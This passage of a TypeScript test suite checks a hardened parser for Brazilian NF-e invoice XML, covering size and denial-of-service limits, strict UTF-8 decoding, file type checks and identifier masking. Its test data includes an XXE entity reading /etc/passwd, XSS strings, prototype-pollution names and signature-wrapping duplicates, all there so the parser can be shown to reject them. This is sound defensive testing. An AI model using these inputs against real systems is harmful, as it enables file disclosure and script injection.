    const attrs = (n: number) => Array.from({ length: n }, (_, i) => `a${i}="1"`).join(" ");
    expect(code(parse(doc({ inf: `<x ${attrs(DEFAULT_LIMITS.maxAttrsPerElement + 1)}/>` })))).toBe("LIMIT_ATTRS");
    expect(code(parse(doc({ inf: `<x ${attrs(DEFAULT_LIMITS.maxAttrsPerElement)}/>` })))).toBe("OK");
    expect(code(parse(doc({ inf: `<x ${attrs(5_000)}/>` })))).toBe("LIMIT_ATTRS");
  });

  it("rejects more than 990 items (TM 8.4) and accepts exactly 990", () => {
    const det = (i: number) => `<det nItem="${i}"><prod><vProd>1.00</vProd></prod></det>`;
    const many = (n: number) => doc({ dets: Array.from({ length: n }, (_, i) => det((i % 990) + 1)).join("") });
    expect(code(parse(many(991)))).toBe("LIMIT_ITEMS");
    const r = ok(parse(many(990)));
    expect(r.summary.items).toHaveLength(990);
    expect(code(parse(many(3), { maxItems: 2 }))).toBe("LIMIT_ITEMS");
  });

  it("keeps at most maxTextChars per element and never stores the excess", () => {
    const tail = "FIMSECRETO";
    const r = ok(parse(doc({ xProd: `${"A".repeat(10_000)}${tail}` })));
    expect(r.summary.items[0].xProd).toHaveLength(120);
    expect(r.summary.items[0].xProd!.endsWith("…")).toBe(true);
    expect(JSON.stringify(r)).not.toContain(tail);
    const tree = scanXml(`<a b="${"x".repeat(9_000)}">${"y".repeat(9_000)}<![CDATA[${"z".repeat(9_000)}]]></a>`, resolveLimits());
    expect(tree.text).toHaveLength(DEFAULT_LIMITS.maxTextChars);
    expect(tree.attrs.b).toHaveLength(DEFAULT_LIMITS.maxTextChars);
  });

  it("pathological inputs finish quickly (no quadratic scan, no catastrophic regex)", () => {
    // Generous bound: the VM is shared. A quadratic path on these sizes takes minutes, not seconds.
    const inputs: [string, string][] = [
      ["'<' flood", "<".repeat(1_500_000)],
      ["'&amp;' flood", doc({ xProd: "&amp;".repeat(300_000) })],
      ["numeric reference flood in attribute", doc({ inf: `<x a="${"&#65;".repeat(300_000)}"/>` })],
      ["whitespace after '<!'", doc({ inf: `<x><!${" ".repeat(1_500_000)}</x>` })],
      ["whitespace between '<!' repeats", doc({ inf: `<x>${"<! ".repeat(400_000)}</x>` })],
      ["unterminated comment over 1.5 MB", `${DECL}<NFe><!--${"-x".repeat(750_000)}`],
      ["unterminated attribute over 1.5 MB", `<NFe a="${"x".repeat(1_500_000)}`],
      ["open tags without close", "<a>".repeat(600_000)],
      ["digit and separator soup in xProd", doc({ xProd: `${"1 ".repeat(1_900)}${"x@".repeat(100)}` })],
      ["dotted digits in xProd", doc({ xProd: "1.".repeat(2_000) })],
      ["at-sign soup in xProd", doc({ xProd: "a@".repeat(2_000) })],
      ["alphanumeric run in xProd", doc({ xProd: "A1".repeat(2_000) })],
      ["close-tag flood", `<a>${"</b>".repeat(400_000)}`],
      ["single 1.9 MB text node", doc({ inf: `<x>${"t".repeat(1_900_000)}</x>` })],
    ];
    for (const [name, xml] of inputs) {
      const t0 = performance.now();
      const r = parse(xml);
      const ms = performance.now() - t0;
      expect(typeof r.ok, name).toBe("boolean");
      expect(ms, name).toBeLessThan(5_000);
    }
  });

  it("parses a 990-item realistic document within a generous bound", () => {
    const one = /<det nItem="1">[\s\S]*?<\/det>/.exec(NFE55)![0];
    const xml = NFE55.replace(/<det nItem="2">[\s\S]*?<\/det>/, "").replace(one, one.repeat(990));
    // Evidence for keeping the 2 MiB default: this layout-maximum note does not fit in 1 MiB.
    expect(enc.encode(xml).byteLength).toBeGreaterThan(1_048_576);
    expect(code(parse(xml, { maxBytes: 1_048_576 }))).toBe("TOO_LARGE");
    expect(enc.encode(xml).byteLength).toBeLessThan(DEFAULT_LIMITS.maxBytes);
    const t0 = performance.now();
    const r = ok(parse(xml));
    expect(performance.now() - t0).toBeLessThan(5_000);
    expect(r.summary.items).toHaveLength(990);
    // 990 x 60000.00 against a declared total of 100000.00: flagged, not silently accepted.
    expect(r.warnings.some((w) => w.code === "TOTAL_MISMATCH")).toBe(true);
  });
});

// ---------------------------------------------------------------------------
// 4. Bytes and files
// ---------------------------------------------------------------------------

describe("bytes entry point — strict UTF-8 only", () => {
  const scanner = { crossCheck: "scanner" as const };
  it("accepts UTF-8 with and without BOM", () => {
    expect(code(parseNfeBytes(enc.encode(NFE55), scanner))).toBe("OK");
    expect(code(parseNfeBytes(Uint8Array.from([0xef, 0xbb, 0xbf, ...enc.encode(doc())]), scanner))).toBe("OK");
    const r = ok(parseNfeBytes(enc.encode(doc({ xProd: "AÇÚCAR CRISTAL — 5kg" })), scanner));
    expect(r.summary.items[0].xProd).toBe("AÇÚCAR CRISTAL — 5kg");
  });

  it.each<[string, number[]]>([
    ["UTF-16 LE BOM", [0xff, 0xfe, 0x3c, 0x00, 0x4e, 0x00]],
    ["UTF-16 BE BOM", [0xfe, 0xff, 0x00, 0x3c, 0x00, 0x4e]],
    ["UTF-32 LE BOM", [0xff, 0xfe, 0x00, 0x00, 0x3c, 0x00, 0x00, 0x00]],
    ["UTF-32 BE BOM", [0x00, 0x00, 0xfe, 0xff, 0x00, 0x00, 0x00, 0x3c]],
    ["UTF-16 LE without BOM", [0x3c, 0x00, 0x4e, 0x00, 0x46, 0x00]],
    ["UTF-16 BE without BOM", [0x00, 0x3c, 0x00, 0x4e]],
    ["Latin-1 byte in text", [...enc.encode("<NFe><x>"), 0xe9, ...enc.encode("</x></NFe>")]],
    ["overlong encoding of '/'", [...enc.encode("<NFe>"), 0xc0, 0xaf, ...enc.encode("</NFe>")]],
    ["overlong encoding of '<'", [0xc0, 0xbc, ...enc.encode("NFe/>")]],
    ["CESU-8 surrogate", [...enc.encode("<NFe>"), 0xed, 0xa0, 0x80, ...enc.encode("</NFe>")]],
    ["truncated multi-byte sequence", [...enc.encode("<NFe>"), 0xe2, 0x82]],
    ["invalid lead byte 0xFF", [...enc.encode("<NFe>"), 0xff, ...enc.encode("</NFe>")]],
  ])("rejects %s", (_n, bytes) => {
    expect(code(parseNfeBytes(Uint8Array.from(bytes), scanner))).toBe("FORBIDDEN_ENCODING");
  });

  it("rejects empty and oversized buffers before decoding", () => {
    expect(code(parseNfeBytes(new Uint8Array(0), scanner))).toBe("EMPTY");
    expect(code(parseNfeBytes(new Uint8Array(DEFAULT_LIMITS.maxBytes + 1), scanner))).toBe("TOO_LARGE");
    expect(code(parseNfeBytes(new Uint8Array(11), { crossCheck: "scanner", limits: { maxBytes: 10 } }))).toBe("TOO_LARGE");
  });

  it("NUL bytes never get through", () => {
    expect(parseNfeBytes(Uint8Array.from([...enc.encode("<NFe>"), 0x00, ...enc.encode("</NFe>")]), scanner).ok).toBe(false);
    expect(code(parseNfeBytes(new Uint8Array(64), scanner))).toBe("FORBIDDEN_ENCODING");
  });
});

describe("file entry point — size and type are checked before a byte is read", () => {
  function fileOf(body: string, over: Partial<{ size: number; name: string; type: string }> = {}) {
    const bytes = enc.encode(body);
    const f = {
      reads: 0,
      size: bytes.byteLength,
      name: "nota.xml" as string | undefined,
      type: "text/xml" as string | undefined,
      arrayBuffer: async () => {
        f.reads++;
        return bytes.buffer.slice(bytes.byteOffset, bytes.byteOffset + bytes.byteLength) as ArrayBuffer;
      },
    };
    return Object.assign(f, over);
  }
  const scanner = { crossCheck: "scanner" as const };

  it("oversized: rejected without reading (TM 8.2)", async () => {
    for (const size of [DEFAULT_LIMITS.maxBytes + 1, 2 * 1024 ** 3, Number.MAX_SAFE_INTEGER, Infinity]) {
      const f = fileOf(NFE55, { size });
      expect(code(await readNfeFile(f, scanner)), String(size)).toBe("TOO_LARGE");
      expect(f.reads).toBe(0);
    }
    const f = fileOf(NFE55, { size: 1_048_577 });
    expect(code(await readNfeFile(f, { crossCheck: "scanner", limits: { maxBytes: 1_048_576 } }))).toBe("TOO_LARGE");
    expect(f.reads).toBe(0);
  });

  it("empty: rejected without reading", async () => {
    const f = fileOf("", { size: 0 });
    expect(code(await readNfeFile(f, scanner))).toBe("EMPTY");
    expect(f.reads).toBe(0);
  });

  it.each(["nota.pdf", "nota.xml.exe", "nota.xml.zip", "nota.html", "nota.svg", "nota.xml ", "nota", "xml", "nota.xmlx", "nota.xml\u0000.png"])(
    "wrong extension %j: rejected without reading",
    async (name) => {
      const f = fileOf(NFE55, { name });
      expect(code(await readNfeFile(f, scanner))).toBe("FILE_TYPE");
      expect(f.reads).toBe(0);
    },
  );

  it.each(["image/svg+xml", "text/html", "application/pdf", "application/zip", "application/xhtml+xml", "text/plain", "application/json", "text/xml-external-parsed-entity"])(
    "wrong MIME %j: rejected without reading",
    async (type) => {
      const f = fileOf(NFE55, { type });
      expect(code(await readNfeFile(f, scanner))).toBe("FILE_TYPE");
      expect(f.reads).toBe(0);
    },
  );

  it("accepts the usual XML names and MIME spellings, reading exactly once", async () => {
    const variants: Partial<{ name: string; type: string }>[] = [
      {},
      { name: "NOTA.XML" },
      { name: "35260699-procNFe.xml", type: "application/xml" },
      { type: "application/xml; charset=utf-8" },
      { type: "TEXT/XML" },
      { type: "" },
      { type: "application/octet-stream" },
      { name: "" },
    ];
    for (const v of variants) {
      const f = fileOf(NFE55, v);
      expect(code(await readNfeFile(f, scanner)), JSON.stringify(v)).toBe("OK");
      expect(f.reads).toBe(1);
    }
    const anonymous = fileOf(NFCE65);
    anonymous.name = undefined;
    anonymous.type = undefined;
    expect(code(await readNfeFile(anonymous, scanner))).toBe("OK");
  });

  it("a lying `size` does not bypass the limit: bytes are re-measured after reading", async () => {
    const f = fileOf(NFE55, { size: 10 });
    expect(code(await readNfeFile(f, { crossCheck: "scanner", limits: { maxBytes: 100 } }))).toBe("TOO_LARGE");
    expect(f.reads).toBe(1);
    const nan = fileOf(NFE55, { size: NaN });
    expect(code(await readNfeFile(nan, { crossCheck: "scanner", limits: { maxBytes: 100 } }))).toBe("TOO_LARGE");
    const negative = fileOf(NFE55, { size: -1 });
    expect(code(await readNfeFile(negative, { crossCheck: "scanner", limits: { maxBytes: 100 } }))).toBe("TOO_LARGE");
  });

  it("a good extension does not launder hostile content", async () => {
    const xxe = `${DECL}<!DOCTYPE NFe [<!ENTITY x SYSTEM "file:///etc/passwd">]>${mini({ xProd: "&x;" })}`;
    expect(code(await readNfeFile(fileOf(xxe), scanner))).toBe("FORBIDDEN_DTD");
    expect(code(await readNfeFile(fileOf("%PDF-1.7"), scanner))).toBe("MALFORMED");
    expect(code(await readNfeFile(fileOf("<html/>"), scanner))).toBe("NOT_NFE");
  });

  it("read failures and non-files become READ_FAILED, never an exception", async () => {
    const rejecting = { size: 10, name: "a.xml", arrayBuffer: () => Promise.reject(new Error("<segredo/>")) };
    const r1 = await readNfeFile(rejecting, scanner);
    expect(code(r1)).toBe("READ_FAILED");
    expect(JSON.stringify(r1)).not.toContain("segredo");
    const throwing = {
      size: 10,
      name: "a.xml",
      arrayBuffer: (): Promise<ArrayBuffer> => {
        throw new Error("sync <segredo/>");
      },
    };
    const r2 = await readNfeFile(throwing, scanner);
    expect(code(r2)).toBe("READ_FAILED");
    expect(JSON.stringify(r2)).not.toContain("segredo");
    for (const bad of [null, undefined, "<NFe/>", 42, {}, { size: 1 }, { size: "1", arrayBuffer: async () => new ArrayBuffer(1) }, { arrayBuffer: async () => new ArrayBuffer(1) }]) {
      expect(code(await readNfeFile(bad as never, scanner))).toBe("READ_FAILED");
    }
  });

  it("works with a real Blob", async () => {
    if (typeof Blob === "undefined") return;
    expect(code(await readNfeFile(new Blob([NFCE65], { type: "text/xml" }), scanner))).toBe("OK");
    expect(code(await readNfeFile(new Blob([NFCE65], { type: "image/png" }), scanner))).toBe("FILE_TYPE");
    expect(code(await readNfeFile(new Blob([]), scanner))).toBe("EMPTY");
  });
});

// ---------------------------------------------------------------------------
// 5. Masking and PII minimisation (C6, C7, C8)
// ---------------------------------------------------------------------------

describe("C7 — masking: identifiers never leave the parser", () => {
  const r55 = ok(parse(NFE55));
  const r65 = ok(parse(NFCE65));

  it("fixtures are synthetic: every CNPJ starts with 99 and has valid check digits (TM 8.8)", () => {
    for (const xml of [NFE55, NFCE65]) {
      const cnpjs = [...xml.matchAll(/<CNPJ>([^<]*)<\/CNPJ>/g)].map((m) => m[1]);
      expect(cnpjs.length).toBeGreaterThan(0);
      for (const c of cnpjs) {
        expect(c.startsWith("99"), c).toBe(true);
        expect(cnpjCheckDigitsOk(c), c).toBe(true);
      }
      // The issuer CNPJ embedded in the access key is the same synthetic one.
      const key = /Id="NFe([0-9]{44})"/.exec(xml)![1];
      expect(cnpjs).toContain(key.slice(6, 20));
      expect(/<tpAmb>2<\/tpAmb>/.test(xml)).toBe(true);
    }
  });

  it("the PII list is live: every needle really occurs in a fixture", () => {
    const both = NFE55 + NFCE65;
    for (const needle of FIXTURE_PII) expect(both.includes(needle), needle).toBe(true);
  });

  it("no identifier, name, address, contact, key or signature survives (TM 8.6)", () => {
    for (const r of [r55, r65]) {
      const json = JSON.stringify(r);
      for (const needle of FIXTURE_PII) expect(json.includes(needle), needle).toBe(false);
      // No run of 11+ consecutive digits anywhere in the result.
      expect(json).not.toMatch(/[0-9]{11,}/);
      expect(json).not.toContain("<");
      expect(json).not.toMatch(/infCpl|xNome|xLgr|enderEmit|Signature|X509|DigestValue|nProt|chNFe/);
      // The same must hold for the facts draft derived from it.
      const draft = JSON.stringify(draftOracleFacts(r.summary));
      for (const needle of FIXTURE_PII) expect(draft.includes(needle), needle).toBe(false);
    }
  });

  it("parties are reduced to kind, constant mask and UF", () => {
    expect(r55.summary.emit).toEqual({ idKind: "CNPJ", idMasked: CNPJ_MASK, uf: "SP", crt: "3" });
    expect(r55.summary.dest).toEqual({ idKind: "CNPJ", idMasked: CNPJ_MASK, uf: "SP", indIEDest: "1" });
    expect(r65.summary.emit).toEqual({ idKind: "CNPJ", idMasked: CNPJ_MASK, uf: "SP", crt: "1" });
    expect(r65.summary.dest).toEqual({ idKind: "CPF", idMasked: CPF_MASK, uf: null, indIEDest: "9" });
    expect(CNPJ_MASK).toBe("**.***.***/****-**");
    expect(CPF_MASK).toBe("***.***.***-**");
    expect(CNPJ_MASK + CPF_MASK).not.toMatch(/[0-9A-Za-z]/);
  });

  it("the mask is constant: two different identifiers are indistinguishable in the output", () => {
    const a = ok(parse(doc({ inf: "<emit><CNPJ>99000123000190</CNPJ></emit><dest><CPF>11144477735</CPF></dest>" })));
    const b = ok(parse(doc({ inf: "<emit><CNPJ>99000789000148</CNPJ></emit><dest><CPF>52998224725</CPF></dest>" })));
    expect(JSON.stringify(a)).toBe(JSON.stringify(b));
  });

  it("masks malformed, alphanumeric and hostile identifiers instead of echoing them", () => {
    const payloads = ["nao-e-cnpj", "AB12CD34EF0190", "99.000.123/0001-90", "<![CDATA[<script>alert(1)</script>]]>", "&lt;img src=x&gt;", "  99000123000190  ", "9".repeat(4000)];
    for (const p of payloads) {
      const r = ok(parse(doc({ inf: `<emit><CNPJ>${p}</CNPJ></emit><dest><CPF>${p}</CPF></dest>` })));
      expect(r.summary.emit, p).toEqual({ idKind: "CNPJ", idMasked: CNPJ_MASK, uf: null, crt: null });
      expect(r.summary.dest, p).toEqual({ idKind: "CPF", idMasked: CPF_MASK, uf: null, indIEDest: null });
      const json = JSON.stringify(r);
      expect(json, p).not.toMatch(/nao-e-cnpj|AB12CD34|99\.000|script|img src|9{11}/);
    }
  });

  it("handles foreign, empty and absent identifiers without leaking", () => {
    const foreign = ok(parse(doc({ inf: "<dest><idEstrangeiro>PASSAPORTE-XK99</idEstrangeiro><enderDest><UF>EX</UF></enderDest></dest>" })));
    expect(foreign.summary.dest).toEqual({ idKind: "FOREIGN", idMasked: "********", uf: "EX", indIEDest: null });
    expect(JSON.stringify(foreign)).not.toContain("XK99");
    const emptyForeign = ok(parse(doc({ inf: "<dest><idEstrangeiro></idEstrangeiro></dest>" })));
    expect(emptyForeign.summary.dest).toMatchObject({ idKind: "FOREIGN", idMasked: null });
    const none = ok(parse(doc()));
    expect(none.summary.emit).toEqual({ idKind: "NONE", idMasked: null, uf: null, crt: null });
    expect(none.summary.dest).toEqual({ idKind: "NONE", idMasked: null, uf: null, indIEDest: null });
    const emptyCnpj = ok(parse(doc({ inf: "<emit><CNPJ> </CNPJ><CPF>11144477735</CPF></emit>" })));
    expect(emptyCnpj.summary.emit).toMatchObject({ idKind: "CPF", idMasked: CPF_MASK });
  });

  it("access key keeps only UF, AAMM and model", () => {
    const stars14 = "*".repeat(14);
    const stars22 = "*".repeat(22);
    expect(r55.summary.accessKeyMasked).toBe(`35 2606 ${stars14} 55 ${stars22}`);
    expect(r65.summary.accessKeyMasked).toBe(`35 2606 ${stars14} 65 ${stars22}`);
    const key = "35260699000123000190550010000012341123456780";
    const masked = maskAccessKey(`NFe${key}`)!;
    expect(masked).toBe(maskAccessKey(key));
    expect(masked.replace(/[* ]/g, "")).toBe("35260655");
    // Alphanumeric CNPJ (2026 format) inside the key.
    expect(maskAccessKey("352606AB12CD34EF0190550010000012341123456780")).toBe(`35 2606 ${stars14} 55 ${stars22}`);
    // Anything that is not exactly a key yields null — never an echo.
    for (const bad of [null, "", "NFe", "NFe123", key.slice(1), `${key}0`, `${key}X`, `${key} 1`, key.toLowerCase().replace("3", "a"), `CTe${key}`, `NFeNFe${key}`, "<script>".padEnd(44, "0")]) {
      expect(maskAccessKey(bad), String(bad)).toBeNull();
    }
    const bogus = ok(parse(doc({ infAttrs: ` Id="NFe-${"9".repeat(40)}"` })));
    expect(bogus.summary.accessKeyMasked).toBeNull();
    expect(JSON.stringify(bogus)).not.toMatch(/9{11}/);
  });

  it("emission timestamp is reduced to a date", () => {
    expect(r55.summary.emissionDate).toBe("2026-06-15");
    expect(JSON.stringify(r55)).not.toContain("10:30");
    const bad = ok(parse(doc({ ide: "<dhEmi>15/06/2026 10:30</dhEmi>" })));
    expect(bad.summary.emissionDate).toBeNull();
    expect(bad.warnings.map((w) => w.field)).toContain("ide.dhEmi");
    expect(JSON.stringify(bad)).not.toContain("15/06");
  });

  describe("free-text scrubbing (xProd, natOp)", () => {
    const cases: [string, string][] = [
      ["CPF 111.444.777-35 ok", `CPF ${CPF_MASK} ok`],
      ["CPF 11144477735 ok", "CPF [número omitido] ok"],
      ["CPF 111 444 777 35 ok", "CPF [número omitido] ok"],
      ["CPF 111.444.77735", `CPF ${CPF_MASK}`],
      ["cnpj 99.000.123/0001-90", `cnpj ${CNPJ_MASK}`],
      ["cnpj 99000123/0001-90", `cnpj ${CNPJ_MASK}`],
      ["cnpj 99000123000190", "cnpj [número omitido]"],
      ["novo AB12CD34EF0190 fim", `novo ${CNPJ_MASK} fim`],
      ["novo AB.12C.D34/EF01-90 fim", `novo ${CNPJ_MASK} fim`],
      ["chave 35260699000123000190550010000012341123456780", "chave [número omitido]"],
      ["GTIN 7890000000017", "GTIN [número omitido]"],
      ["cel 11 99999-0000 x", "cel [número omitido] x"],
      ["mail a.b@c.example aqui", "mail [e-mail omitido] aqui"],
      ["dois a@b.example c@d.example", "dois [e-mail omitido] [e-mail omitido]"],
      ["  PARAFUSO \n\t 10X50  ", "PARAFUSO 10X50"],
      ["PARAFUSO 10X50 NCM 7318 LOTE 2026/06", "PARAFUSO 10X50 NCM 7318 LOTE 2026/06"],
      ["TV 55POL 4K 3840x2160 120Hz", "TV 55POL 4K 3840x2160 120Hz"],
    ];
    it.each(cases)("%j", (input, expected) => {
      expect(scrubFreeText(input)).toBe(expected);
      // Same behaviour end to end through the parser.
      const xml = doc({ xProd: input.replace(/&/g, "&amp;").replace(/</g, "&lt;") });
      expect(xProdOf(parse(xml))).toBe(expected);
    });

    it("blank becomes null; output is bounded", () => {
      expect(scrubFreeText(null)).toBeNull();
      expect(scrubFreeText("")).toBeNull();
      expect(scrubFreeText(" \n\t ")).toBeNull();
      expect(scrubFreeText("x".repeat(500))).toHaveLength(120);
      expect(scrubFreeText("x".repeat(500), 10)).toBe(`${"x".repeat(9)}…`);
      expect(scrubFreeText("x".repeat(120))).toBe("x".repeat(120));
    });

    it("natOp is scrubbed and capped at 60 characters", () => {
      const r = ok(parse(doc({ ide: `<natOp>VENDA P/ CPF 111.444.777-35 ${"N".repeat(100)}</natOp>` })));
      expect(r.summary.natOp!.startsWith(`VENDA P/ CPF ${CPF_MASK}`)).toBe(true);
      expect(r.summary.natOp).toHaveLength(60);
    });

    it("truncation cannot cut a mask open and expose digits", () => {
      for (let pad = 100; pad <= 125; pad++) {
        const out = scrubFreeText(`${"x".repeat(pad)} 111.444.777-35 99.000.123/0001-90 11144477735`)!;
        expect(out, String(pad)).not.toMatch(/[0-9]/);
      }
    });

    it("closed gap: phone numbers, CEPs and other 8+ digit runs are masked", () => {
      expect(scrubFreeText("FONE 1130000000 FIM")).toBe("FONE [número omitido] FIM");
      expect(scrubFreeText("tel (11) 3000-0000")).toBe("tel [número omitido]");
      expect(scrubFreeText("cel (11) 9 8888-7777 ok")).toBe("cel [número omitido] ok");
      expect(scrubFreeText("+55 11 98888-7777")).toBe("+[número omitido]");
      expect(scrubFreeText("fixo 3000-0000")).toBe("fixo [número omitido]");
      expect(scrubFreeText("CEP 01310-100")).toBe("CEP [número omitido]");
      expect(scrubFreeText("CEP 01310100")).toBe("CEP [número omitido]");
      for (const s of ["FONE 1130000000", "(11)30000000", "11 3000 0000", "11.3000.0000", "3000-0000", "98888-7777"]) {
        expect(scrubFreeText(`a ${s} b`), s).not.toMatch(/[0-9]{4}/);
      }
    });
    it("ordinary short numbers in a description survive the scrub", () => {
      for (const s of ["PARAFUSO M8 X 50 MM", "CABO 2 X 1,5 MM 100 M", "LOTE 1234567", "CX C/ 12 UN 500 ML", "TINTA 18 L REF 4521", "ACO 1020 3/4 POL"]) {
        expect(scrubFreeText(s), s).toBe(s);
      }
    });
    it("closed gap: every address in an e-mail list is masked, whatever separates them", () => {
      expect(scrubFreeText("dois a@b.example,c@d.example")).toBe("dois [e-mail omitido],[e-mail omitido]");
      for (const sep of [",", ";", ", ", "; ", " ", "/", ":"]) {
        const out = scrubFreeText(`x a@b.example${sep}c@d.example y`)!;
        expect(out, sep).not.toMatch(/example|@/);
      }
      expect(scrubFreeText("<a@b.example> (c@d.example) [e@f.example] \"g@h.example\"")).not.toMatch(/example|@/);
    });
  });

  it("markup-looking text stays inert text: the consumer must render it as text (TM 8.12)", () => {
    const r = ok(parse(doc({ xProd: "&lt;img src=x onerror=alert(1)&gt;" })));
    // Decoded once into a plain string; it is data, and nothing in the module renders it as HTML.
    expect(r.summary.items[0].xProd).toBe("<img src=x onerror=alert(1)>");
    expect(typeof r.summary.items[0].xProd).toBe("string");
  });

  it("closed gap: lone surrogates in pasted text are rejected; well-formed pairs are kept", () => {
    for (const bad of ["A\uD800B", "A\uDC00B", "\uDC00", "A\uD800", "\uD800\uD800\uDC00", "\uD83D\uDE00\uDE00", "\uDE00\uD83D"]) {
      expect(code(parse(doc({ xProd: bad }))), JSON.stringify(bad)).toBe("FORBIDDEN_CHAR");
    }
    expect(code(parse(`${doc()}\uD800`))).toBe("FORBIDDEN_CHAR");
    expect(xProdOf(parse(doc({ xProd: "A\uD83D\uDE00B\uD83D\uDE00" })))).toBe("A\uD83D\uDE00B\uD83D\uDE00");
  });
});

describe("C6 — allow-list extraction", () => {
  const SUMMARY_KEYS = ["accessKeyMasked", "dest", "emissionDate", "emit", "finNFe", "idDest", "indFinal", "items", "layoutVersion", "model", "natOp", "protocolStatus", "schema", "signaturePresent", "signatureVerified", "totals", "tpAmb", "tpNF"];
  const ITEM_KEYS = ["cest", "cfop", "cofins", "ibscbs", "icms", "indTot", "ipi", "is", "issqn", "nItem", "ncm", "pis", "qCom", "uCom", "vDesc", "vFrete", "vOutro", "vProd", "vSeg", "vUnCom", "xProd"];
  const TOTALS_KEYS = ["ibscbs", "issqn", "vBC", "vCOFINS", "vDesc", "vFCP", "vFrete", "vICMS", "vICMSDeson", "vII", "vIPI", "vIS", "vNF", "vNFTot", "vOutro", "vPIS", "vProd", "vST", "vSeg"];
  const keys = (o: object) => Object.keys(o).sort();

  it("result and summary expose exactly the allow-listed keys (TM 8.7)", () => {
    for (const xml of [NFE55, NFCE65, doc()]) {
      const r = ok(parse(xml));
      expect(keys(r)).toEqual(["engine", "ok", "summary", "warnings"]);
      expect(keys(r.summary)).toEqual(SUMMARY_KEYS);
      expect(keys(r.summary.totals)).toEqual(TOTALS_KEYS);
      for (const it of r.summary.items) expect(keys(it)).toEqual(ITEM_KEYS);
      for (const w of r.warnings) for (const k of Object.keys(w)) expect(["code", "field", "message"]).toContain(k);
      expect(r.summary.schema).toBe("somi.nfe-summary/1");
    }
    const s = ok(parse(NFE55)).summary;
    expect(keys(s.emit)).toEqual(["crt", "idKind", "idMasked", "uf"]);
    expect(keys(s.dest)).toEqual(["idKind", "idMasked", "indIEDest", "uf"]);
    expect(keys(s.items[0].icms!)).toEqual(["csosn", "cst", "group", "orig", "pICMS", "pRedBC", "vBC", "vFCP", "vICMS", "vICMSDeson", "vICMSST"]);
    expect(keys(s.items[0].ipi!)).toEqual(["cst", "pIPI", "vBC", "vIPI"]);
    expect(keys(s.items[0].pis!)).toEqual(["cst", "pAliq", "vBC", "vTrib"]);
    expect(keys(s.items[0].ibscbs!)).toEqual(["cClassTrib", "cst", "pCBS", "pIBSMun", "pIBSUF", "pRedAliqCBS", "pRedAliqIBSMun", "pRedAliqIBSUF", "vBC", "vCBS", "vIBS", "vIBSMun", "vIBSUF"]);
  });

  it("unknown elements and attributes are ignored, wherever they sit", () => {
    const marker = "ZZNAOLISTADOZZ";
    const xml = doc({
      infAttrs: ` data-x="${marker}"`,
      ide: `<${marker}>${marker}</${marker}><xJust>${marker}</xJust>`,
      inf: `<emit><xNome>${marker}</xNome><xFant>${marker}</xFant><IE>${marker}</IE><enderEmit><xLgr>${marker}</xLgr><fone>${marker}</fone></enderEmit></emit><transp><transporta><CNPJ>99000123000190</CNPJ><xNome>${marker}</xNome></transporta><veicTransp><placa>${marker}</placa></veicTransp></transp>`,
      prod: `<cProd>${marker}</cProd><cEAN>${marker}</cEAN><infAdProd>${marker}</infAdProd>`,
      after: `<infAdic><infCpl>${marker}</infCpl><obsCont xCampo="${marker}"><xTexto>${marker}</xTexto></obsCont></infAdic><pag><detPag><card><CNPJ>99000123000190</CNPJ></card></detPag></pag><infRespTec><email>${marker}@x.example</email></infRespTec>`,
    });
    const r = ok(parse(xml));
    const json = JSON.stringify(r);
    expect(json).not.toContain(marker);
    expect(json).not.toContain("99000123000190");
  });

  it("is immune to prototype-named elements and attributes", () => {
    const xml = doc({
      inf: `<__proto__ __proto__="x" constructor="y" toString="z"><constructor><prototype polluted="1"/></constructor></__proto__><emit><__proto__><CNPJ>1</CNPJ></__proto__></emit>`,
    });
    const r = ok(parse(xml));
    expect(({} as Record<string, unknown>).polluted).toBeUndefined();
    expect(Object.prototype.hasOwnProperty.call(Object.prototype, "polluted")).toBe(false);
    expect(r.summary.emit.idKind).toBe("NONE");
    const tree = scanXml(`<a __proto__="1" constructor="2" hasOwnProperty="3"/>`, resolveLimits());
    expect(Object.getPrototypeOf(tree.attrs)).toBeNull();
    expect(Object.keys(tree.attrs).sort()).toEqual(["__proto__", "constructor", "hasOwnProperty"]);
  });

  it("a repeated element that the layout allows once rejects the document (no first-wins, no last-wins)", () => {
    // Signature-wrapping style: a decoy copy placed before or after the real one.
    const dup: [string, string][] = [
      ["ide after", NFE55.replace("</ide>", "</ide><ide><mod>65</mod><tpAmb>1</tpAmb></ide>")],
      ["ide before", NFE55.replace("<ide>", "<ide><mod>65</mod></ide><ide>")],
      ["total", NFE55.replace("<total>", "<total><ICMSTot><vNF>1.00</vNF></ICMSTot></total><total>")],
      ["ICMSTot", NFE55.replace("<ICMSTot>", "<ICMSTot><vNF>1.00</vNF></ICMSTot><ICMSTot>")],
      ["emit", NFE55.replace("<emit>", "<emit><CRT>1</CRT></emit><emit>")],
      ["dest", NFE55.replace("<dest>", "<dest><CPF>11144477735</CPF></dest><dest>")],
      ["leaf mod", NFE55.replace("<mod>55</mod>", "<mod>55</mod><mod>65</mod>")],
      ["leaf vNF", NFE55.replace("<vNF>", "<vNF>1.00</vNF><vNF>")],
      ["leaf CNPJ", NFE55.replace("<CNPJ>", "<CNPJ>99000123000190</CNPJ><CNPJ>")],
      ["prod", NFE55.replace("<prod>", "<prod><vProd>1.00</vProd></prod><prod>")],
      ["imposto", NFE55.replace("<imposto>", "<imposto/><imposto>")],
      ["two ICMS variants", NFE55.replace("<ICMS00>", "<ICMS20><vICMS>0.00</vICMS></ICMS20><ICMS00>")],
      ["Signature", NFE55.replace("<Signature ", `<Signature xmlns="http://www.w3.org/2000/09/xmldsig#"/><Signature `)],
      ["protNFe", NFE55.replace("<protNFe", `<protNFe><infProt><cStat>100</cStat></infProt></protNFe><protNFe`)],
    ];
    for (const [name, xml] of dup) {
      expect(xml, name).not.toBe(NFE55);
      expect(parse(xml), name).toEqual({ ok: false, error: { code: "DUPLICATE_ELEMENT", message: messageFor("DUPLICATE_ELEMENT") } });
    }
  });

  describe("C5 — namespace", () => {
    const wrong = { ok: false, error: { code: "WRONG_NAMESPACE", message: messageFor("WRONG_NAMESPACE") } };

    it("closed gap: a document in a foreign namespace, or in none, is rejected (TM 8.4)", () => {
      expect(parse(doc({ ns: "urn:evil" }))).toEqual(wrong);
      expect(parse(doc({ ns: null }))).toEqual(wrong);
      for (const ns of ["http://www.portalfiscal.inf.br/nfe/", "HTTP://WWW.PORTALFISCAL.INF.BR/NFE", "http://www.portalfiscal.inf.br/cte", "https://www.portalfiscal.inf.br/nfe", "http://www.portalfiscal.inf.br/nfe#"]) {
        expect(code(parse(doc({ ns }))), ns).toBe("WRONG_NAMESPACE");
      }
      expect(code(parse(`${DECL}<nfeProc>${mini()}</nfeProc>`))).toBe("WRONG_NAMESPACE");
